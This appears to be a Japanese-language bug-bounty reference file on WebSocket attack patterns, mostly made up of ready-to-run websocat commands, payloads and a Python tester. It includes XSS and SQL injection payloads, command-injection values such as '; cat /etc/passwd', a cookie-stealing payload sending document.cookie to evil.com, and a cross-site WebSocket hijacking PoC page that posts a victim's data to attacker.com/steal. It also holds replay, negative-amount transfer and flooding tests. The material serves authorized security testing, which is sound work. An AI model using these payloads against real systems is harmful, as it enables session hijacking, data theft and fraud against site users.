# WebSocket 攻撃パターン

## 概要

WebSocket は双方向リアルタイム通信を実現するプロトコルであり、チャット、ゲーム、金融データフィード、通知システムなど広範なアプリケーションで採用されている。HTTP とは異なる接続モデルのため、通常の HTTP セキュリティ機構（CSRF トークン等）が適用されないケースが多く、独自の脆弱性パターンが存在する。

---

## 接続レベル認可テスト

### トークンなし接続

```bash
# websocat を使用したトークンなし接続試行
websocat wss://target.com/ws

# または認証ヘッダーなしで接続
websocat --header "Origin: https://target.com" wss://target.com/ws

# JavaScript での接続テスト（ブラウザコンソール）
const ws = new WebSocket('wss://target.com/ws');
ws.onmessage = e => console.log(e.data);
ws.onopen = () => ws.send(JSON.stringify({type: "subscribe", channel: "all"}));
```

### 失効したトークンでの接続

```bash
# ログアウト後、古いトークンで接続を試みる
OLD_TOKEN="expired_jwt_or_session_token"
websocat "wss://target.com/ws?token=${OLD_TOKEN}"

# または Upgrade リクエストに古いセッション Cookie を付加
websocat --header "Cookie: session=${OLD_TOKEN}" wss://target.com/ws
```

### 他ユーザーのトークンでの接続

```bash
# Account A のトークンで Account B のチャンネルに接続
USER_A_TOKEN="user_a_jwt"
websocat -H "Authorization: Bearer ${USER_A_TOKEN}" \
  "wss://target.com/ws/rooms/user_b_private_room"

# 接続後にデータが受信できる場合は認可不備
```

---

## メッセージレベル認可テスト

### 他ユーザーデータの要求

```bash
# 接続後、他ユーザーのリソースを要求するメッセージを送信
websocat wss://target.com/ws <<'EOF'
{"type": "get_messages", "user_id": "other_user_id", "room_id": "private_room"}
EOF

# user_id を変えながらメッセージをテスト
for uid in 1 2 3 4 5; do
    echo '{"type": "get_user_data", "user_id": '$uid'}' | \
      websocat wss://target.com/ws
done
```

### 管理者コマンドの送信

```bash
# 一般ユーザーセッションで管理者コマンドを送信
websocat -H "Cookie: session=user_session" wss://target.com/ws <<'EOF'
{"type": "admin_command", "action": "get_all_users"}
{"type": "system", "command": "shutdown"}
{"type": "broadcast", "message": "XSS test", "target": "all"}
EOF
```

### ロールパラメータの操作

```bash
# メッセージ内のロールパラメータを変更
echo '{"type": "join", "room": "admin", "role": "admin"}' | \
  websocat wss://target.com/ws
```

---

## メッセージインジェクション

### XSS via WebSocket メッセージ

```bash
# チャットメッセージへの XSS 埋め込み
echo '{"type": "message", "content": "<img src=x onerror=alert(document.cookie)>", "room": "general"}' | \
  websocat wss://target.com/ws

# より高度なペイロード（CSP バイパス）
echo '{"type": "message", "content": "<svg onload=fetch(`https://evil.com?c=`+document.cookie)>"}' | \
  websocat wss://target.com/ws
```

### SQL インジェクション via WebSocket

```bash
# WebSocket メッセージのフィールドへの SQLi
echo '{"type": "search", "query": "test'\'' OR 1=1 --"}' | \
  websocat wss://target.com/ws

echo '{"type": "get_user", "username": "admin'\'' UNION SELECT password FROM users--"}' | \
  websocat wss://target.com/ws
```

### コマンドインジェクション

```bash
# サーバー側でコマンド実行される可能性のあるフィールド
echo '{"type": "ping", "host": "target.com; id"}' | \
  websocat wss://target.com/ws

echo '{"type": "export", "filename": "report.pdf; cat /etc/passwd"}' | \
  websocat wss://target.com/ws
```

---

## CSWSH (Cross-Site WebSocket Hijacking)

### 攻撃の原理

WebSocket のハンドシェイクは Origin ヘッダーの検証が行われない場合、任意のオリジンから接続が確立できる。これにより、悪意あるページから被害者のセッションを使って WebSocket 接続を乗っ取ることができる。

### 検出方法

```bash
# Origin ヘッダーを変更して接続を試みる
websocat --header "Origin: https://evil.com" wss://target.com/ws

# null origin でのテスト
websocat --header "Origin: null" wss://target.com/ws

# 許可された Origin のサブドメインでのテスト
websocat --header "Origin: https://attacker.target.com" wss://target.com/ws
```

### PoC HTML（CSWSH）

```html
<!-- evil.com/exploit.html として被害者にアクセスさせる -->
<!DOCTYPE html>
<html>
<body>
<script>
// 被害者のブラウザからターゲットへの WebSocket 接続
// 被害者のセッション Cookie が自動的に送信される
const ws = new WebSocket('wss://target.com/ws');

ws.onopen = function() {
    // 被害者のセッションで機密データを要求
    ws.send(JSON.stringify({
        type: 'get_user_data',
        include_private: true
    }));
};

ws.onmessage = function(event) {
    // 取得したデータを攻撃者のサーバーに送信
    fetch('https://attacker.com/steal', {
        method: 'POST',
        body: event.data
    });
};
</script>
</body>
</html>
```

---

## メッセージの改竄/リプレイ

### メッセージの改竄

Burp Suite の WebSocket インターセプトを使用:

1. Burp Suite → Proxy → WebSockets history を有効化
2. WebSocket メッセージをインターセプト
3. メッセージ内容を変更して転送

```bash
# websocat でのメッセージ改竄テスト
# まず正常なメッセージを観察してから改竄版を送信
echo '{"type": "transfer", "amount": 100, "to": "user_b"}' | \
  websocat wss://target.com/ws

# amount を変更
echo '{"type": "transfer", "amount": -999, "to": "attacker"}' | \
  websocat wss://target.com/ws
```

### リプレイ攻撃

```bash
# タイムスタンプ/ノンスなしのメッセージを記録・再送
# (例: 送金メッセージを2回送信)
MSG='{"type": "payment", "amount": 100, "to": "merchant_id"}'
for i in 1 2 3 4 5; do
    echo $MSG | websocat wss://target.com/ws
    sleep 0.1
done
```

---

## DoS テスト

**注意**: DoS テストは必ずスコープ内で許可を得てから実施すること。

### 大量メッセージ送信

```bash
# レート制限の確認
for i in $(seq 1 1000); do
    echo '{"type": "ping"}' | websocat wss://target.com/ws
done
# 接続が切断されるまでの回数を確認
```

### 大サイズメッセージ

```bash
# 大きなペイロードを送信
python3 -c "print('{\"type\": \"message\", \"content\": \"' + 'A'*100000 + '\"}')" | \
  websocat wss://target.com/ws
```

---

## 検出手法

### WebSocket エンドポイントの発見

```bash
# JS ファイルから WebSocket URL を検出
./scripts/discovery/js_analysis.sh TARGET_URL | grep -i "websocket\|wss://\|ws://"

# ページソースから検索
curl -s https://target.com/ | grep -Eo "wss?://[^\"'> ]+"

# WebSocket 専用の発見スクリプト
./scripts/discovery/websocket_discover.sh TARGET_URL
```

### Burp Suite での WebSocket テスト

1. Proxy → Options → WebSocket でインターセプトを有効化
2. ターゲットアプリの WebSocket 通信を観察
3. Repeater を使ってメッセージを手動で変更・再送
4. Extensions → Turbo Intruder でレート制限テスト

### websocat での基本テスト手順

```bash
# 1. 接続確立
websocat -v wss://target.com/ws

# 2. 認証なし接続
websocat --no-close wss://target.com/ws

# 3. カスタムヘッダー付き接続
websocat \
  --header "Authorization: Bearer TOKEN" \
  --header "Origin: https://target.com" \
  wss://target.com/ws

# 4. 双方向通信テスト（標準入力から送信）
websocat wss://target.com/ws -

# 5. メッセージのログ取得
websocat -v wss://target.com/ws 2>&1 | tee ws_log.txt
```

---

## WebSocket 認証テストスクリプト

```python
#!/usr/bin/env python3
"""WebSocket 認証・認可テスト"""
import asyncio
import websockets
import json

TARGET = "wss://target.com/ws"

async def test_no_auth():
    """認証なしでの接続テスト"""
    try:
        async with websockets.connect(TARGET) as ws:
            await ws.send(json.dumps({"type": "get_user_data"}))
            response = await asyncio.wait_for(ws.recv(), timeout=5)
            print(f"[NO AUTH] Response: {response[:200]}")
    except Exception as e:
        print(f"[NO AUTH] Error: {e}")

async def test_idor(my_token, other_user_id):
    """他ユーザーデータへの IDOR テスト"""
    headers = {"Authorization": f"Bearer {my_token}"}
    async with websockets.connect(TARGET, extra_headers=headers) as ws:
        await ws.send(json.dumps({
            "type": "get_messages",
            "user_id": other_user_id
        }))
        response = await asyncio.wait_for(ws.recv(), timeout=5)
        print(f"[IDOR] Response for user {other_user_id}: {response[:200]}")

async def test_cswsh():
    """Origin 検証テスト"""
    headers = {"Origin": "https://evil.com"}
    try:
        async with websockets.connect(TARGET, extra_headers=headers) as ws:
            print("[CSWSH] Connection accepted from evil.com origin - VULNERABLE")
    except Exception as e:
        print(f"[CSWSH] Connection rejected: {e} - Protected")

asyncio.run(test_no_auth())
```

---

## ツール/スクリプト連携

```bash
# WebSocket エンドポイント発見
./scripts/discovery/websocket_discover.sh TARGET_URL

# WebSocket 認証テスト
./scripts/auth/websocket_auth_tester.sh TARGET_WS_URL TOKEN

# JS ファイル解析（WebSocket URL 検出）
./scripts/discovery/js_analysis.sh TARGET_URL
```

---

## 報奨金傾向

| 脆弱性 | 影響度 | 報奨金レンジ |
|--------|--------|-------------|
| CSWSH（セッション乗っ取り） | High-Critical | $2,000 - $15,000 |
| WebSocket 経由 IDOR | High | $1,000 - $8,000 |
| WebSocket 経由 XSS（ストアド） | High | $1,000 - $5,000 |
| 認証なし接続（機密データ） | Critical | $3,000 - $20,000 |
| 管理者コマンドの無認可実行 | Critical | $5,000 - $30,000 |
| WebSocket 経由 SQLi | High | $2,000 - $10,000 |
| メッセージリプレイ（金銭影響） | High | $3,000 - $15,000 |

---

## 関連リファレンス

- `references/attack_patterns/authz_bypass_patterns.md` - 認可バイパス全般
- `references/attack_patterns/idor_patterns.md` - IDOR パターン
- `references/app_archetypes/api_platform.md` - API プラットフォームの WebSocket
- `scripts/auth/websocket_auth_tester.sh` - 認証テストスクリプト
- `scripts/discovery/websocket_discover.sh` - エンドポイント発見スクリプト
